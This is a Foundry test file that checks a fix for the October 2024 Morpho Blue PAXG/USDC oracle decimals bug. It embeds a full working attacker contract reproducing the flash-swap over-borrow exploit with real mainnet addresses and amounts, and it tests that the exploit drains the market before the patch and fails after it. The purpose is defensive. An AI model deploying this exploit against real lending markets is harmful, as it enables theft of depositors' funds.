// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";
import {
    MorphoChainlinkOracleV2,
    IERC20Decimals,
    IERC4626,
    AggregatorV3Interface
} from "../patch/src/src/morpho-chainlink/MorphoChainlinkOracleV2.sol";

// Patch verification for the Morpho Blue PAXG/USDC market (Oct 2024).
//
// The vulnerable oracle 0xDd1778F7... is a MorphoChainlinkOracleV2 deployed with
// baseTokenDecimals = quoteTokenDecimals = 8 (the feed decimals) instead of PAXG = 18 /
// USDC = 6, so its immutable SCALE_FACTOR is 1e36 instead of 1e24 and price() is 1e12 too high.
//
// The fix (patch/fix.diff): the constructor takes the base and quote tokens instead of two
// hand-typed decimals and reads `decimals()` from them. The bug lives entirely in a value
// the constructor bakes into an immutable, so the patched oracle is deployed from
// patch/src/... with the original deployment's arguments (same feeds, no vaults, samples 1,
// tokens PAXG and USDC in place of the two decimals) and its runtime is placed at the
// market's oracle address. patch/runtime/<address>.hex is that runtime;
// test_patched_runtimeMatchesConstructorBuild proves it is exactly what the patched
// constructor produces.
//
// Run: _shared/run_poc.sh 2024-10-MorphoBlue_exp --match-path test/MorphoBlue_patch.sol -vv

interface IERC20P {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

struct MarketParamsP {
    address loanToken;
    address collateralToken;
    address oracle;
    address irm;
    uint256 lltv;
}

interface IMorphoP {
    function setAuthorization(address authorized, bool newIsAuthorized) external;
    function supplyCollateral(MarketParamsP memory marketParams, uint256 assets, address onBehalf, bytes memory data)
        external;
    function borrow(MarketParamsP memory marketParams, uint256 assets, uint256 shares, address onBehalf, address receiver)
        external
        returns (uint256, uint256);
}

interface IMorphoBundlerP {
    function MORPHO() external view returns (address);
    function erc20TransferFrom(address asset, uint256 amount) external payable;
    function morphoSupplyCollateral(MarketParamsP memory marketParams, uint256 assets, address onBehalf, bytes memory data)
        external
        payable;
    function morphoBorrow(
        MarketParamsP memory marketParams,
        uint256 assets,
        uint256 shares,
        uint256 slippageAmount,
        address receiver
    ) external payable;
    function multicall(bytes[] memory data) external payable;
}

interface IUniswapV2PairP {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes memory data) external;
}

interface IUniswapV3PoolP {
    function swap(address recipient, bool zeroForOne, int256 amountSpecified, uint160 sqrtPriceLimitX96, bytes calldata data)
        external
        returns (int256 amount0, int256 amount1);
    function token0() external view returns (address);
}

interface IOracleP {
    function price() external view returns (uint256);
    function SCALE_FACTOR() external view returns (uint256);
}

address constant USDC = 0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48;
address constant PAXG = 0x45804880De22913dAFE09f4980848ECE6EcbAf78;
address constant MORPHO = 0xBBBBBbbBBb9cC5e90e3b3Af64bdAF62C37EEFFCb;
address constant MORPHO_BUNDLER = 0x4095F064B8d3c3548A3bebfd0Bbfd04750E30077;
address constant PAXG_WETH_V2_PAIR = 0x9C4Fe5FFD9A9fC5678cFBd93Aa2D4FD684b67C4C;
address constant PAXG_USDC_V3_PAIR = 0xB431c70f800100D87554ac1142c4A94C5Fe4C0C4;
address constant MORPHO_ORACLE = 0xDd1778F71a4a1C6A0eFebd8AE9f8848634CE1101;
address constant MORPHO_IRM = 0x870aC11D48B15DB9a138Cf899d20F13F79Ba00BC;
uint256 constant MORPHO_LLTV = 915_000_000_000_000_000;
address constant PAXG_USD_FEED = 0x7C4561Bb0F2d6947BeDA10F667191f6026E7Ac0c;
address constant USDC_USD_FEED = 0xC5774412Dbd3734A5925936f320EE91a2940488D;

function marketParams() pure returns (MarketParamsP memory) {
    return MarketParamsP({
        loanToken: USDC, collateralToken: PAXG, oracle: MORPHO_ORACLE, irm: MORPHO_IRM, lltv: MORPHO_LLTV
    });
}

/// The DeFiHackLabs attack from test/MorphoBlue_exp.sol (same calls, same amounts), moved into
/// its own contract so it can run against both oracle versions.
contract MorphoBlueAttacker {
    uint160 internal constant MIN_SQRT_RATIO = 4_295_128_739;
    uint160 internal constant MAX_SQRT_RATIO = 1_461_446_703_485_210_103_287_273_052_203_988_822_378_723_970_342;
    uint256 public constant PAXG_FLASHLOAN_AMOUNT = 132_577_813_003_136_114;
    uint256 public constant USDC_SWAP_AMOUNT = 420 * 1e6;
    uint256 public constant BORROW_ASSETS = 230_002_486_670;
    uint256 public constant BORROW_SLIPPAGE_AMOUNT = 226_898_039_801_385_921;

    function run() external {
        IUniswapV2PairP(PAXG_WETH_V2_PAIR).swap(PAXG_FLASHLOAN_AMOUNT, 0, address(this), new bytes(100));
        uint256 paxgBal = IERC20P(PAXG).balanceOf(address(this));
        if (paxgBal > 0) _v3Swap(PAXG, USDC, paxgBal);
    }

    function uniswapV2Call(address, uint256 amount0, uint256, bytes calldata) external {
        require(msg.sender == PAXG_WETH_V2_PAIR, "Invalid caller");
        require(IERC20P(PAXG).approve(MORPHO_BUNDLER, amount0), "Approval failed");

        IMorphoP(IMorphoBundlerP(MORPHO_BUNDLER).MORPHO()).setAuthorization(MORPHO_BUNDLER, true);
        bytes[] memory calls = new bytes[](3);
        calls[0] = abi.encodeWithSelector(IMorphoBundlerP.erc20TransferFrom.selector, PAXG, PAXG_FLASHLOAN_AMOUNT);
        calls[1] = abi.encodeWithSelector(
            IMorphoBundlerP.morphoSupplyCollateral.selector, marketParams(), PAXG_FLASHLOAN_AMOUNT, address(this), ""
        );
        calls[2] = abi.encodeWithSelector(
            IMorphoBundlerP.morphoBorrow.selector,
            marketParams(),
            BORROW_ASSETS,
            uint256(0),
            BORROW_SLIPPAGE_AMOUNT,
            address(this)
        );
        IMorphoBundlerP(MORPHO_BUNDLER).multicall(calls);

        _v3Swap(USDC, PAXG, USDC_SWAP_AMOUNT);
        uint256 fee = ((amount0 * 3) / 997) + 1;
        IERC20P(PAXG).transfer(PAXG_WETH_V2_PAIR, amount0 + fee);
    }

    function _v3Swap(address tokenIn, address tokenOut, uint256 amount) internal {
        bool zeroForOne = tokenIn < tokenOut;
        uint160 limit = zeroForOne ? MIN_SQRT_RATIO + 1 : MAX_SQRT_RATIO - 1;
        IUniswapV3PoolP(PAXG_USDC_V3_PAIR).swap(
            address(this), zeroForOne, int256(amount), limit, zeroForOne ? bytes("1") : bytes("")
        );
    }

    function uniswapV3SwapCallback(int256 amount0Delta, int256 amount1Delta, bytes calldata data) external {
        require(msg.sender == PAXG_USDC_V3_PAIR, "Invalid caller");
        bool zeroForOne = data.length > 0;
        address tokenOut = zeroForOne
            ? IUniswapV3PoolP(PAXG_USDC_V3_PAIR).token0()
            : IUniswapV3PoolP(PAXG_USDC_V3_PAIR).token0() == USDC ? PAXG : USDC;
        uint256 amountOut = uint256(zeroForOne ? amount0Delta : amount1Delta);
        IERC20P(tokenOut).transfer(msg.sender, amountOut);
    }
}

contract MorphoBluePatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xdd1778f71a4a1c6a0efebd8ae9f8848634ce1101.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 20_956_051);
        vm.label(MORPHO_ORACLE, "MorphoChainlinkOracleV2 (PAXG/USDC)");
        vm.label(MORPHO, "Morpho Blue");
    }

    /// The patched oracle, built by its own constructor with the original deployment's
    /// arguments (tx 0x1adb1aa3..., block 20,640,779) except that the two decimals
    /// (8 and 8) are replaced by the two tokens.
    function _deployPatched() internal returns (MorphoChainlinkOracleV2) {
        return new MorphoChainlinkOracleV2(
            IERC4626(address(0)),
            1,
            AggregatorV3Interface(PAXG_USD_FEED),
            AggregatorV3Interface(address(0)),
            IERC20Decimals(PAXG),
            IERC4626(address(0)),
            1,
            AggregatorV3Interface(USDC_USD_FEED),
            AggregatorV3Interface(address(0)),
            IERC20Decimals(USDC)
        );
    }

    function _applyPatch() internal {
        vm.etch(MORPHO_ORACLE, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: on the original oracle the attack walks away with the market's USDC.
    function test_vulnerable_exploitDrainsMarket() public {
        uint256 morphoUsdcBefore = IERC20P(USDC).balanceOf(MORPHO);
        emit log_named_uint("vulnerable: oracle SCALE_FACTOR", IOracleP(MORPHO_ORACLE).SCALE_FACTOR());
        emit log_named_uint("vulnerable: oracle price()", IOracleP(MORPHO_ORACLE).price());

        MorphoBlueAttacker attacker = new MorphoBlueAttacker();
        attacker.run();

        uint256 profit = IERC20P(USDC).balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker USDC", profit, 6);
        emit log_named_decimal_uint("vulnerable: Morpho USDC lost", morphoUsdcBefore - IERC20P(USDC).balanceOf(MORPHO), 6);
        assertEq(IOracleP(MORPHO_ORACLE).SCALE_FACTOR(), 1e36, "deployed SCALE_FACTOR");
        assertEq(profit, 229_644_222_182, "attacker keeps 229,644.22 USDC");
        assertEq(morphoUsdcBefore - IERC20P(USDC).balanceOf(MORPHO), 230_002_486_670, "market lends 230,002.49 USDC");
    }

    /// The same attack against the patched oracle: the borrow fails Morpho's health check.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 morphoUsdcBefore = IERC20P(USDC).balanceOf(MORPHO);
        emit log_named_uint("patched: oracle SCALE_FACTOR", IOracleP(MORPHO_ORACLE).SCALE_FACTOR());
        emit log_named_uint("patched: oracle price()", IOracleP(MORPHO_ORACLE).price());

        MorphoBlueAttacker attacker = new MorphoBlueAttacker();
        vm.expectRevert(bytes("insufficient collateral"));
        attacker.run();

        emit log_named_decimal_uint("patched: attacker USDC", IERC20P(USDC).balanceOf(address(attacker)), 6);
        emit log_named_decimal_uint("patched: Morpho USDC", IERC20P(USDC).balanceOf(MORPHO), 6);
        assertEq(IERC20P(USDC).balanceOf(address(attacker)), 0, "attacker gets nothing");
        assertEq(IERC20P(USDC).balanceOf(MORPHO), morphoUsdcBefore, "market keeps its USDC");
    }

    /// The runtime placed at the oracle address is exactly what the patched constructor builds
    /// from the real tokens: SCALE_FACTOR = 1e(36 + 6 + 8 - 18 - 8) = 1e24.
    function test_patched_runtimeMatchesConstructorBuild() public {
        MorphoChainlinkOracleV2 fresh = _deployPatched();
        assertEq(fresh.SCALE_FACTOR(), 1e24, "SCALE_FACTOR from token decimals");
        assertEq(address(fresh).code, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))), "runtime file");
    }

    /// The patched oracle still prices the market correctly: 1 PAXG = ~2,664.83 USDC, so an
    /// honest borrower can take up to 91.5% of that against 1 PAXG and no more.
    function test_patched_honestBorrowWithinLltv() public {
        _applyPatch();
        uint256 p = IOracleP(MORPHO_ORACLE).price();
        emit log_named_uint("patched: oracle price()", p);
        // price() = USDC base units per PAXG base unit, scaled by 1e36
        uint256 usdcPerPaxg = p * 1e18 / 1e36;
        emit log_named_decimal_uint("patched: USDC per 1 PAXG", usdcPerPaxg, 6);
        assertGt(usdcPerPaxg, 2_600e6);
        assertLt(usdcPerPaxg, 2_700e6);

        address alice = makeAddr("alice");
        vm.prank(PAXG_WETH_V2_PAIR);
        IERC20P(PAXG).transfer(alice, 1e18);

        vm.startPrank(alice);
        IERC20P(PAXG).approve(MORPHO, type(uint256).max);
        IMorphoP(MORPHO).supplyCollateral(marketParams(), 1e18, alice, "");

        // 91.5% of ~2,664.83 = ~2,438.3 USDC: 2,500 USDC is over the limit
        vm.expectRevert(bytes("insufficient collateral"));
        IMorphoP(MORPHO).borrow(marketParams(), 2_500e6, 0, alice, alice);

        IMorphoP(MORPHO).borrow(marketParams(), 2_000e6, 0, alice, alice);
        vm.stopPrank();
        assertEq(IERC20P(USDC).balanceOf(alice), 2_000e6, "alice borrowed 2,000 USDC");
    }
}
